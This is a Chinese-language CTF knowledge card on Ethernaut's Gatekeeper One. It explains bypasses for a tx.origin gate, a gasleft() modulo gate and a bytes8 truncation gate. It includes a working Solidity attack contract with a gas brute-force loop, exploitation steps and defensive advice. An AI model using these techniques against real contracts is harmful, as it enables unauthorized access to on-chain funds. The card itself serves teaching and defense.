---
id: blockchain-solidity-gatekeeper-one-txorigin-gasleft-typecheck-bypass
title: Gatekeeper One 三重门绕过：中间合约满足 msg.sender != tx.origin、爆破 gas 使 gasleft()%8191==0、按 uint 截断规则构造 bytes8 key
type: scenario
domain: blockchain
path: blockchain/solidity
technique: gatekeeper-one-txorigin-gasleft-typecheck-bypass
aliases:
- Gatekeeper One
- gasleft 8191 爆破
- msg.sender != tx.origin 绕过
- tx.origin 代理合约
- gateThree 类型转换
- uint32 uint16 uint64 截断比较
- Ethernaut 13
tags:
- solidity
- evm
- ctf
- ethernaut
- txorigin
- gasleft
- type-conversion
- access-control
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V824
  verified_at: '2026-11-15T17:45:27+08:00'
  notes: 已对照原文与18图核对：gateOne（msg.sender != tx.origin）、gateTwo（gasleft().mod(8191)==0，call{gas:i+150+8191*3} 循环爆破）、gateThree（uint32/uint16/uint64 截断与 key 0xAAAAAAAA00004261 构造）与原文逐项一致；图01 logaddr 回显玩家地址 0x8837...4261，与原文一致。原文 EXP 里循环内 (bool result,...) 遮蔽外层 result 导致 emit 恒 false 的笔误，卡片 PoC 已修正为内层 r 并给 result 赋值。pragma ^0.6.0 为题目环境，未设 affected_versions。dedup：top 候选均为其它 Ethernaut 关卡卡（extcodesize、delegatecall、array 下溢等），非同链，新增成立；Gatekeeper Two 的 extcodesize 构造期绕过由既有 verified 卡覆盖，跳过合理。未执行 PoC。
---

## 一句话结论

Gatekeeper One 的 `enter` 需要同时通过三个修饰器：`msg.sender != tx.origin`（用攻击合约做中间调用者即可）、`gasleft().mod(8191) == 0`（进入函数时的剩余 gas 必须是 8191 的整数倍，用 `call{gas:...}` 循环爆破偏移量）、以及 `bytes8 _gateKey` 的 uint64/uint32/uint16 截断比较（高 4 字节非零、低 32 位等于低 16 位、低 16 位等于 `tx.origin` 地址低 2 字节）。原文在测试链上按此构造 key `0xAAAAAAAA00004261` 并循环试 gas，成功把 `entrant` 改为玩家地址。

## 原理

- **gateOne：msg.sender 与 tx.origin 的区别**：`msg.sender` 是当前调用的直接发起者，`tx.origin` 是最初发起整笔交易的外部账户。调用链 D(EOA)→B(合约)→A(目标) 中，对 A 而言 `msg.sender=B`、`tx.origin=D`。只要部署一个攻击合约去调 `enter`，两者必然不同，`require(msg.sender != tx.origin)` 通过——这也是真实世界里 tx.origin 鉴权可被中间合约/钓鱼绕过的根因。
- **gateTwo：gasleft() 取模**：`gasleft()` 返回执行到该语句时剩余 gas，EVM 的 gas 消耗是确定性的，但受编译器版本与优化选项影响，难以离线精确预测。做法是用 `call{gas: X}` 给内层调用指定 gas，`X = 8191*n + x`，其中 x 是进入 `enter` 到执行 `require(gasleft().mod(8191)==0)` 之间消耗的 gas；在循环里遍历 x（原文 `for i<120 { call{gas: i+150+8191*3} }`）即可命中。
- **gateThree：Solidity 整型截断规则**（以 key=0x12345678deadbeef 为例）：
  - `uint32(uint64(key))` 取低 32 位（0xdeadbeef），`uint16(uint64(key))` 取低 16 位（0xbeef）；比较时 uint16 提升为 uint32 左侧补零（0x0000beef），故第一条要求 key 形如 `0x????????0000????`（低 32 位的高 16 位为 0）；
  - 第二条要求 `uint32(uint64(key)) != uint64(key)`，即高 32 位至少有一个 bit 非 0（保证 key 不全是低位）；
  - 第三条要求低 16 位等于 `uint16(tx.origin)`，即 key 的最低 2 字节是玩家 EOA 地址的低 2 字节。
  - 原文示例 `0xAAAAAAAA00004261`：高 32 位非零、低 32 位 0x00004261 等于低 16 位、低 2 字节 0x4261 为玩家地址尾缀。
- **为什么成立**：三个判断分别基于调用上下文、执行 gas 与类型转换语义，都是"可被调用方构造"的量；攻击者拥有部署合约与指定 gas 的自由，检查组合并不构成安全边界。

## 触发条件

- 目标合约用 `tx.origin` 与 `msg.sender` 的差异来区分 EOA/合约（如禁止合约调用、仅 EOA 可操作），且没有额外白名单/签名校验。
- 存在依赖 `gasleft()` 的取模/范围检查（此类检查本身是可爆破的）。
- `bytes8` 等窄类型参数参与截断比较，且攻击者知道 `tx.origin` 地址。
- 攻击者能部署中间合约并指定内层调用 gas（EVM/call 均支持）。

## 利用步骤

1. 部署攻击合约，把目标地址写入状态；用 `target.call{gas: i+150+8191*3}(abi.encodeWithSignature("enter(bytes8)", key))` 循环尝试不同 gas 偏移，`result == true` 即命中。
2. 构造 key：高 4 字节任取非零（如 `0xAAAAAAAA`），第 5–6 字节置 0，最低 2 字节取玩家地址低 2 字节（示例 `0xAAAAAAAA00004261`）。
3. 调用 `exploit()`，命中后 `entrant` 被设置为 `tx.origin`（玩家）；再用 `entrant()` 读回确认。
4. 若 gas 消耗随编译版本变化，调整循环基数（`150+8191*3`）或扩大爆破范围。

## PoC

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

interface GatekeeperOne {
    function entrant() external returns (address);
    function enter(bytes8 _gateKey) external returns (bool);
}

contract attack {
    GatekeeperOne gatekeeperOne;
    address target;
    address entrant;
    event log(bool);
    event logaddr(address);

    constructor(address _addr) public { target = _addr; }

    function exploit() public {
        // 高 4 字节非零 + 中间 2 字节为 0 + 最低 2 字节 = 玩家地址低 2 字节
        bytes8 key = 0xAAAAAAAA00004261;
        bool result;
        for (uint256 i = 0; i < 120; i++) {
            (bool r, ) = address(target).call{gas: i + 150 + 8191 * 3}(
                abi.encodeWithSignature("enter(bytes8)", key));
            if (r) { result = true; break; }
        }
        emit log(uint32(uint64(key)) == uint16(uint64(key)));
        emit log(uint32(uint64(key)) != uint64(key));
        emit log(uint32(uint64(key)) == uint16(address(tx.origin)));
        emit log(result);
    }

    function getentrant() public {
        gatekeeperOne = GatekeeperOne(target);
        entrant = gatekeeperOne.entrant();
        emit logaddr(entrant);
    }
}
```

```text
# 原文验证：exploit() 后 getentrant() 返回玩家地址（0x8837...4261），提交关卡即完成
```

## 变体与关联

- 同为"合约身份/调用上下文"绕过：`extcodesize` 在构造期为 0，见 [[blockchain-solidity-extcodesize-constructor-iscontract-bypass]]（Gatekeeper Two 的核心 gate）。
- tx.origin 鉴权的真实攻击面是钓鱼/中间合约代发交易；本卡的中间合约正是这一原理的 CTF 化。
- gasleft 取模不是安全校验：任何"剩余 gas 满足某数学关系"的检查都可以用指定 gas 与爆破偏移通过；防御应移除这类判定。

## 检测与防御

- 检测/审计：搜索 `tx.origin` 参与 require 的授权逻辑、`gasleft()` 取模/范围判断、窄整型截断比较；链上监控同一目标被大量不同 gas 的失败调用后突然成功（爆破特征）。
- 防御：不要用 `tx.origin` 做授权或 EOA 判定，使用 `msg.sender`、EIP-712 签名与显式白名单；不要用 `gasleft()` 作为安全条件；对窄类型参数做显式范围校验而不是依赖截断语义。
